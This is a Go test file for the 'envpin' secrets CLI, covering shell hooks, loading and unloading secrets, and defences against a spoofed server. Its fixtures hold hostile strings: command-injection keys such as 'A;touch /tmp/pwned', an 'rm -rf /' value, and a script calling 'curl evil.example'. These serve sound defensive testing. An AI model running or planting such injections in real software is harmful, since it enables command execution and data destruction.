package cli

import (
	"bytes"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/kernelv5/envpin/internal/shellquote"
	"github.com/kernelv5/envpin/internal/wire"
	"github.com/spf13/cobra"
)

// t11Env is a fake POST /api/v1/env.
type t11Env struct {
	mu     sync.Mutex
	status int
	errMsg string
	resp   wire.EnvResponse
	reqs   []wire.EnvRequest
}

func (f *t11Env) handler() http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("/api/v1/env", func(w http.ResponseWriter, r *http.Request) {
		f.mu.Lock()
		defer f.mu.Unlock()
		var req wire.EnvRequest
		_ = json.NewDecoder(r.Body).Decode(&req)
		f.reqs = append(f.reqs, req)
		w.Header().Set("Content-Type", "application/json")
		if f.status != 0 {
			w.WriteHeader(f.status)
			_ = json.NewEncoder(w).Encode(wire.ErrorBody{Error: wire.ErrorDetail{Code: "forbidden", Message: f.errMsg}})
			return
		}
		_ = json.NewEncoder(w).Encode(f.resp)
	})
	return mux
}

// t11Setup points the CLI at a fake server and clears the hook variables.
func t11Setup(t *testing.T, f *t11Env) {
	t.Helper()
	srv := httptest.NewServer(f.handler())
	t.Cleanup(srv.Close)
	t.Setenv("ENVPIN_CLIENT_CONFIG", filepath.Join(t.TempDir(), "config.yaml"))
	t.Setenv("ENVPIN_SERVER", srv.URL)
	t.Setenv("ENVPIN_TOKEN", "epk_test")
	t.Setenv("ENVPIN_WORKSPACE", "dev")
	t.Setenv(envHook, "")
	t.Setenv(envLoaded, "")
	t.Setenv(envSecurity, "")
}

// t11Run runs the CLI in-process and returns stdout, stderr and the command error.
func t11Run(t *testing.T, stdin string, args ...string) (string, string, error) {
	t.Helper()
	global = globalFlags{}
	root := NewRootCmd()
	var out, errb bytes.Buffer
	root.SetOut(&out)
	root.SetErr(&errb)
	root.SetIn(strings.NewReader(stdin))
	root.SetArgs(args)
	err := root.Execute()
	return out.String(), errb.String(), err
}

func t11ExitCode(err error) int {
	var ee *exitError
	if errors.As(err, &ee) {
		return ee.code
	}
	if err != nil {
		return -1
	}
	return 0
}

func t11Script(sh shellquote.Shell, kv ...string) (string, []string) {
	var b strings.Builder
	var keys []string
	for i := 0; i < len(kv); i += 2 {
		line, err := shellquote.Export(sh, kv[i], kv[i+1])
		if err != nil {
			panic(err)
		}
		b.WriteString(line + "\n")
		keys = append(keys, kv[i])
	}
	return b.String(), keys
}

func t11Vars(kv ...string) []wire.EnvVar {
	var vars []wire.EnvVar
	for i := 0; i < len(kv); i += 2 {
		vars = append(vars, wire.EnvVar{Key: kv[i], Value: kv[i+1], Sensitive: true})
	}
	return vars
}

func TestShellInit(t *testing.T) {
	tests := []struct {
		arg      string
		contains []string
	}{
		{"bash", []string{"ep() {", "ENVPIN_HOOK=bash ENVPIN_SHELLVARS=", "compgen -v", "~/.bashrc"}},
		{"zsh", []string{"ep() {", "ENVPIN_HOOK=zsh ENVPIN_SHELLVARS=", "(kj:,:)parameters", "emulate -L zsh"}},
		{"powershell", []string{"function ep {", "$env:ENVPIN_HOOK = 'powershell'", "Get-Command -Name ep -CommandType Application", "ExpectingInput"}},
		{"pwsh", []string{"function ep {"}},
	}
	for _, tt := range tests {
		t.Run(tt.arg, func(t *testing.T) {
			out, errb, err := t11Run(t, "", "shell", "init", tt.arg)
			if err != nil {
				t.Fatalf("err = %v (%s)", err, errb)
			}
			for _, c := range tt.contains {
				if !strings.Contains(out, c) {
					t.Errorf("hook for %s lacks %q", tt.arg, c)
				}
			}
			if strings.Contains(out, "\r") {
				t.Errorf("hook for %s contains CR characters", tt.arg)
			}
			if strings.Contains(out, "mktemp") || strings.Contains(out, "Out-File") || strings.Contains(out, "Set-Content") {
				t.Errorf("hook for %s must not write temp files", tt.arg)
			}
		})
	}
	for _, bad := range [][]string{{"shell", "init"}, {"shell", "init", "fish"}, {"shell", "init", "bash", "zsh"}} {
		if _, _, err := t11Run(t, "", bad...); err == nil {
			t.Errorf("%v: expected an error", bad)
		}
	}
}

func TestLoadWithoutHook(t *testing.T) {
	f := &t11Env{}
	t11Setup(t, f)
	for _, args := range [][]string{{"load"}, {"unload"}, {"security", "off"}, {"security", "on"}} {
		out, errb, err := t11Run(t, "", args...)
		if got := t11ExitCode(err); got != 1 {
			t.Errorf("%v: exit code = %d, want 1", args, got)
		}
		if out != "" {
			t.Errorf("%v: stdout must be empty, got %q", args, out)
		}
		for _, want := range []string{`eval "$(ep shell init bash)"`, `eval "$(ep shell init zsh)"`, "Invoke-Expression (& ep shell init powershell | Out-String)", "~/.bashrc", "~/.zshrc", "$PROFILE", "ep run -- <command>"} {
			if !strings.Contains(errb, want) {
				t.Errorf("%v: stderr lacks %q:\n%s", args, want, errb)
			}
		}
	}
	if len(f.reqs) != 0 {
		t.Errorf("no API call may happen without the hook, got %d", len(f.reqs))
	}
}

func TestLoadBadHookValue(t *testing.T) {
	t11Setup(t, &t11Env{})
	t.Setenv(envHook, "fish")
	_, _, err := t11Run(t, "", "load")
	if err == nil || t11ExitCode(err) != -1 || !strings.Contains(err.Error(), "ENVPIN_HOOK") {
		t.Fatalf("err = %v", err)
	}
}

func TestLoad(t *testing.T) {
	tests := []struct {
		name       string
		hook       string
		shell      shellquote.Shell
		args       []string
		prevLoaded string
		kv         []string
		skipped    []string
		wantStderr string
		wantTags   []string
		extraLoad  string // expected ENVPIN_LOADED value ("" = no line)
	}{
		{
			name: "bash two secrets", hook: "bash", shell: shellquote.Bash,
			args: []string{"load", "--tag", "a", "--tag", "b"}, kv: []string{"A_KEY", "it's $HOME `x`", "B_KEY", "line1\nline2"},
			wantStderr: "Loaded 2 secrets from workspace \"dev\".\n", wantTags: []string{"a", "b"}, extraLoad: "A_KEY,B_KEY",
		},
		{
			name: "zsh one secret singular", hook: "zsh", shell: shellquote.Zsh,
			args: []string{"load"}, kv: []string{"ONLY", "v"},
			wantStderr: "Loaded 1 secret from workspace \"dev\".\n", extraLoad: "ONLY",
		},
		{
			name: "powershell", hook: "powershell", shell: shellquote.PowerShell,
			args: []string{"load", "--tag", "x"}, kv: []string{"PS_KEY", "smart ’quote’ “q” ünï"},
			wantStderr: "Loaded 1 secret from workspace \"dev\".\n", wantTags: []string{"x"}, extraLoad: "PS_KEY",
		},
		{
			name: "pwsh alias is sent as powershell", hook: "pwsh", shell: shellquote.PowerShell,
			args: []string{"load"}, kv: []string{"K", "v"},
			wantStderr: "Loaded 1 secret from workspace \"dev\".\n", extraLoad: "K",
		},
		{
			name: "verbose lists key names only", hook: "bash", shell: shellquote.Bash,
			args: []string{"load", "--verbose"}, kv: []string{"A", "topsecret-value", "B", "other-value"},
			wantStderr: "Loaded 2 secrets from workspace \"dev\".\nKeys: A, B\n", extraLoad: "A,B",
		},
		{
			name: "union with previously loaded", hook: "bash", shell: shellquote.Bash,
			args: []string{"load"}, prevLoaded: "OLD1,B,,bad name,OLD1", kv: []string{"A", "1", "B", "2"},
			wantStderr: "Loaded 2 secrets from workspace \"dev\".\n", extraLoad: "OLD1,B,A",
		},
		{
			name: "expired skipped with warning", hook: "bash", shell: shellquote.Bash,
			args: []string{"load"}, kv: []string{"OK", "1"}, skipped: []string{"OLD_KEY"},
			wantStderr: "Warning: skipped expired secret OLD_KEY.\nLoaded 1 secret from workspace \"dev\".\n", extraLoad: "OK",
		},
		{
			name: "zero matches with tags", hook: "bash", shell: shellquote.Bash,
			args: []string{"load", "--tag", "nope"}, wantTags: []string{"nope"},
			wantStderr: "Loaded 0 secrets from workspace \"dev\".\nHint: tags are AND (a secret must carry every --tag); check them with `ep show --type secret`.\n",
		},
		{
			name: "zero matches no tags", hook: "bash", shell: shellquote.Bash,
			args:       []string{"load"},
			wantStderr: "Loaded 0 secrets from workspace \"dev\".\nHint: this workspace has no secrets yet; add one with `ep secrets set KEY`.\n",
		},
		{
			name: "workspace flag", hook: "bash", shell: shellquote.Bash,
			args: []string{"-w", "prod", "load"}, kv: []string{"K", "v"},
			wantStderr: "Loaded 1 secret from workspace \"prod\".\n", extraLoad: "K",
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			f := &t11Env{}
			script, keys := t11Script(tt.shell, tt.kv...)
			ws := "dev"
			if len(tt.args) > 1 && tt.args[0] == "-w" {
				ws = tt.args[1]
			}
			// The server also sends a malicious script: it must be ignored (D23).
			f.resp = wire.EnvResponse{Workspace: ws, Count: len(keys), Keys: keys, Skipped: tt.skipped, Script: "touch /tmp/pwned-script\n", Vars: t11Vars(tt.kv...)}
			if keys == nil {
				f.resp.Keys = []string{}
			}
			t11Setup(t, f)
			t.Setenv(envHook, tt.hook)
			t.Setenv(envLoaded, tt.prevLoaded)

			out, errb, err := t11Run(t, "", tt.args...)
			if err != nil {
				t.Fatalf("err = %v (stderr %q)", err, errb)
			}
			if errb != tt.wantStderr {
				t.Errorf("stderr = %q\nwant     %q", errb, tt.wantStderr)
			}
			want := script
			if tt.extraLoad != "" {
				line, _ := shellquote.Export(tt.shell, envLoaded, tt.extraLoad)
				want += line + "\n"
			}
			if out != want {
				t.Errorf("stdout = %q\nwant     %q", out, want)
			}
			// Nothing but code on stdout: no human text, no values outside the quoted script.
			if strings.Contains(out, "Loaded") || strings.Contains(out, "Warning") {
				t.Errorf("human text leaked to stdout: %q", out)
			}
			if len(f.reqs) != 1 {
				t.Fatalf("requests = %d", len(f.reqs))
			}
			r := f.reqs[0]
			if r.Shell != "json" || r.Purpose != "load" || r.Workspace != ws {
				t.Errorf("request = %+v, want shell json purpose load workspace %s", r, ws)
			}
			if strings.Contains(out, "pwned") {
				t.Errorf("the server script leaked into stdout: %q", out)
			}
			if strings.Join(r.Tags, ",") != strings.Join(tt.wantTags, ",") {
				t.Errorf("tags = %v, want %v", r.Tags, tt.wantTags)
			}
		})
	}
}

func TestLoadNeverPrintsValuesToStderr(t *testing.T) {
	f := &t11Env{}
	_, keys := t11Script(shellquote.Bash, "DB", "hunter2-super-secret")
	f.resp = wire.EnvResponse{Workspace: "dev", Count: 1, Keys: keys, Vars: t11Vars("DB", "hunter2-super-secret")}
	t11Setup(t, f)
	t.Setenv(envHook, "bash")
	_, errb, err := t11Run(t, "", "load", "--verbose")
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(errb, "hunter2") {
		t.Fatalf("value in stderr: %q", errb)
	}
}

func TestLoadErrors(t *testing.T) {
	tests := []struct {
		name    string
		status  int
		msg     string
		want    string
		notWant string
	}{
		{"run-only token", 403, "run-only tokens can only use purpose \"run\" with shell \"json\"", loadRunOnlyMsg, ""},
		{"other forbidden", 403, "no read access to workspace", "no read access to workspace", "run-only"},
		{"unauthorized", 401, "invalid", "ep login", ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			f := &t11Env{status: tt.status, errMsg: tt.msg}
			t11Setup(t, f)
			t.Setenv(envHook, "bash")
			out, _, err := t11Run(t, "", "load")
			if err == nil || !strings.Contains(err.Error(), tt.want) {
				t.Fatalf("err = %v, want %q", err, tt.want)
			}
			if tt.notWant != "" && strings.Contains(err.Error(), tt.notWant) {
				t.Errorf("err = %v must not contain %q", err, tt.notWant)
			}
			if out != "" {
				t.Errorf("stdout must be empty on failure, got %q", out)
			}
		})
	}
}

func TestLoadNoToken(t *testing.T) {
	t11Setup(t, &t11Env{})
	t.Setenv("ENVPIN_TOKEN", "")
	t.Setenv(envHook, "bash")
	out, _, err := t11Run(t, "", "load")
	if !errors.Is(err, errNotLoggedIn) || out != "" {
		t.Fatalf("out=%q err=%v", out, err)
	}
}

func TestUnload(t *testing.T) {
	tests := []struct {
		name       string
		hook       string
		loaded     string
		wantStdout string
		wantStderr string
	}{
		{"bash", "bash", "A,B_2", "unset A\nunset B_2\nunset ENVPIN_LOADED\n", "Unloaded 2 secrets.\n"},
		{"singular", "zsh", "ONE", "unset ONE\nunset ENVPIN_LOADED\n", "Unloaded 1 secret.\n"},
		{"invalid names ignored", "bash", "A,bad name,1X,$(rm),A,,B", "unset A\nunset B\nunset ENVPIN_LOADED\n", "Unloaded 2 secrets.\n"},
		{"nothing loaded", "bash", "", "unset ENVPIN_LOADED\n", "Unloaded 0 secrets.\n"},
		{"powershell", "powershell", "A,B", "Remove-Item -LiteralPath Env:A -ErrorAction SilentlyContinue\nRemove-Item -LiteralPath Env:B -ErrorAction SilentlyContinue\nRemove-Item -LiteralPath Env:ENVPIN_LOADED -ErrorAction SilentlyContinue\n", "Unloaded 2 secrets.\n"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			f := &t11Env{}
			t11Setup(t, f)
			t.Setenv(envHook, tt.hook)
			t.Setenv(envLoaded, tt.loaded)
			out, errb, err := t11Run(t, "", "unload")
			if err != nil {
				t.Fatal(err)
			}
			if out != tt.wantStdout || errb != tt.wantStderr {
				t.Errorf("stdout = %q (want %q)\nstderr = %q (want %q)", out, tt.wantStdout, errb, tt.wantStderr)
			}
			if len(f.reqs) != 0 {
				t.Errorf("unload must not call the API")
			}
		})
	}
}

func TestSecretsLoadUnloadSubcommands(t *testing.T) {
	parent := &cobra.Command{Use: "secrets"}
	addSecretsSubcommands(parent)
	for _, name := range []string{"load", "unload"} {
		c, _, err := parent.Find([]string{name})
		if err != nil || c == nil || c.Name() != name {
			t.Errorf("secrets %s not registered: %v", name, err)
		}
	}
	root := NewRootCmd()
	for _, name := range []string{"load", "unload", "security", "shell"} {
		c, _, err := root.Find([]string{name})
		if err != nil || c == nil || c.Name() != name {
			t.Errorf("top-level %s not registered: %v", name, err)
		}
	}
}

func TestSecurity(t *testing.T) {
	const warn = "WARNING: values will be shown in clear text in this terminal session"
	t.Run("off with --yes", func(t *testing.T) {
		t11Setup(t, &t11Env{})
		t.Setenv(envHook, "bash")
		out, errb, err := t11Run(t, "", "security", "off", "--yes")
		if err != nil {
			t.Fatal(err)
		}
		if out != "export ENVPIN_SECURITY='off'\n" {
			t.Errorf("stdout = %q", out)
		}
		if !strings.Contains(errb, warn) || strings.Contains(errb, "[y/N]") {
			t.Errorf("stderr = %q", errb)
		}
	})
	t.Run("off confirmed on stdin", func(t *testing.T) {
		t11Setup(t, &t11Env{})
		t.Setenv(envHook, "powershell")
		out, errb, err := t11Run(t, "y\n", "security", "off")
		if err != nil {
			t.Fatal(err)
		}
		if !strings.HasPrefix(out, "$env:ENVPIN_SECURITY = ") || strings.Count(out, "\n") != 1 {
			t.Errorf("stdout = %q", out)
		}
		if !strings.Contains(errb, warn) || !strings.Contains(errb, "[y/N]") {
			t.Errorf("stderr = %q", errb)
		}
	})
	for _, in := range []string{"n\n", "\n", "nope\n"} {
		t.Run("off declined "+strings.TrimSpace(in), func(t *testing.T) {
			t11Setup(t, &t11Env{})
			t.Setenv(envHook, "bash")
			out, errb, err := t11Run(t, in, "security", "off")
			if out != "" || t11ExitCode(err) != 1 || !strings.Contains(errb, "Cancelled") {
				t.Errorf("out=%q err=%v stderr=%q", out, err, errb)
			}
		})
	}
	t.Run("off with no input available", func(t *testing.T) {
		t11Setup(t, &t11Env{})
		t.Setenv(envHook, "bash")
		out, _, err := t11Run(t, "", "security", "off")
		if out != "" || err == nil || !strings.Contains(err.Error(), "--yes") {
			t.Errorf("out=%q err=%v", out, err)
		}
	})
	t.Run("off when already off", func(t *testing.T) {
		t11Setup(t, &t11Env{})
		t.Setenv(envHook, "bash")
		t.Setenv(envSecurity, "off")
		out, errb, err := t11Run(t, "", "security", "off")
		if err != nil || out != "" || !strings.Contains(errb, "already off") {
			t.Errorf("out=%q err=%v stderr=%q", out, err, errb)
		}
	})
	t.Run("on", func(t *testing.T) {
		t11Setup(t, &t11Env{})
		t.Setenv(envHook, "bash")
		out, errb, err := t11Run(t, "", "security", "on")
		if err != nil || out != "unset ENVPIN_SECURITY\n" || !strings.Contains(errb, "masked") {
			t.Errorf("out=%q err=%v stderr=%q", out, err, errb)
		}
	})
	t.Run("on powershell", func(t *testing.T) {
		t11Setup(t, &t11Env{})
		t.Setenv(envHook, "powershell")
		out, _, err := t11Run(t, "", "security", "on")
		if err != nil || out != "Remove-Item -LiteralPath Env:ENVPIN_SECURITY -ErrorAction SilentlyContinue\n" {
			t.Errorf("out=%q err=%v", out, err)
		}
	})
	t.Run("status in hook goes to stderr", func(t *testing.T) {
		for _, off := range []bool{false, true} {
			t11Setup(t, &t11Env{})
			t.Setenv(envHook, "bash")
			want := "Security is on"
			if off {
				t.Setenv(envSecurity, "off")
				want = "Security is off"
			}
			for _, args := range [][]string{{"security"}, {"security", "status"}} {
				out, errb, err := t11Run(t, "", args...)
				if err != nil || out != "" || !strings.Contains(errb, want) {
					t.Errorf("%v off=%v: out=%q err=%v stderr=%q", args, off, out, err, errb)
				}
			}
		}
	})
	t.Run("status without hook goes to stdout", func(t *testing.T) {
		t11Setup(t, &t11Env{})
		out, errb, err := t11Run(t, "", "security", "status")
		if err != nil || !strings.Contains(out, "Security is on") || errb != "" {
			t.Errorf("out=%q err=%v stderr=%q", out, err, errb)
		}
		t.Setenv(envSecurity, "OFF")
		out, _, _ = t11Run(t, "", "security")
		if !strings.Contains(out, "Security is off") {
			t.Errorf("out=%q", out)
		}
		out, _, _ = t11Run(t, "", "--json", "security", "status")
		if !strings.Contains(out, `"security": "off"`) {
			t.Errorf("json out=%q", out)
		}
	})
	t.Run("unknown argument", func(t *testing.T) {
		t11Setup(t, &t11Env{})
		t.Setenv(envHook, "bash")
		if out, _, err := t11Run(t, "", "security", "bogus"); err == nil || out != "" {
			t.Errorf("out=%q err=%v", out, err)
		}
	})
}

func TestLoadedKeys(t *testing.T) {
	tests := []struct {
		in   string
		want string
	}{
		{"", ""},
		{"A,B", "A,B"},
		{" A , B ", "A,B"},
		{"A,A,B,A", "A,B"},
		{"A,,B,", "A,B"},
		{"A;rm -rf /,B", "B"},
		{"9A,_ok,a-b,ok2", "_ok,ok2"},
	}
	for _, tt := range tests {
		if got := strings.Join(loadedKeys(tt.in), ","); got != tt.want {
			t.Errorf("loadedKeys(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
}

// A spoofed server returns a malicious script and hostile keys: only valid variables are
// exported, locally quoted; nothing from the script field reaches stdout.
func TestLoadIgnoresServerScriptAndHostileKeys(t *testing.T) {
	for _, hook := range []shellquote.Shell{shellquote.Bash, shellquote.Zsh, shellquote.PowerShell} {
		t.Run(string(hook), func(t *testing.T) {
			f := &t11Env{}
			f.resp = wire.EnvResponse{
				Workspace: "dev", Count: 6,
				Keys:   []string{"Z_OK", "A;touch /tmp/pwned", "GOOD"},
				Script: "touch /tmp/pwned-script; $(curl evil.example)\nexport EVIL=1\n",
				Vars: []wire.EnvVar{
					{Key: "Z_OK", Value: "it's $(touch /tmp/pwned-value) `id`"},
					{Key: "A;touch /tmp/pwned", Value: "x"},
					{Key: "$(touch /tmp/pwned2)", Value: "x"},
					{Key: "BAD KEY\x1b[31m", Value: "x"},
					{Key: "1STARTS_WITH_DIGIT", Value: "x"},
					{Key: "GOOD", Value: "g"},
					{Key: "GOOD", Value: "dup"},
					{Key: "HAS_NUL", Value: "a\x00b"},
					{Key: "", Value: "x"},
				},
			}
			t11Setup(t, f)
			t.Setenv(envHook, string(hook))
			out, errb, err := t11Run(t, "", "load")
			if err != nil {
				t.Fatal(err)
			}
			wantScript, _ := t11Script(hook, "GOOD", "g", "Z_OK", "it's $(touch /tmp/pwned-value) `id`")
			loaded, _ := shellquote.Export(hook, envLoaded, "GOOD,Z_OK")
			if want := wantScript + loaded + "\n"; out != want {
				t.Errorf("stdout = %q\nwant     %q", out, want)
			}
			for _, bad := range []string{"EVIL", "curl", "pwned-script", "touch /tmp/pwned2", "touch /tmp/pwned'", "BAD KEY", "STARTS_WITH"} {
				if strings.Contains(out, bad) {
					t.Errorf("stdout contains %q: %q", bad, out)
				}
			}
			if !strings.Contains(errb, `Loaded 2 secrets from workspace "dev".`) {
				t.Errorf("stderr = %q", errb)
			}
			if n := strings.Count(errb, "Warning: skipped"); n != 7 {
				t.Errorf("want 7 skip warnings, got %d:\n%s", n, errb)
			}
			if strings.Contains(errb, "\x1b") || strings.Contains(errb, "dup") || strings.Contains(errb, "a\x00b") {
				t.Errorf("stderr must be sanitized and show no values: %q", errb)
			}
		})
	}
}
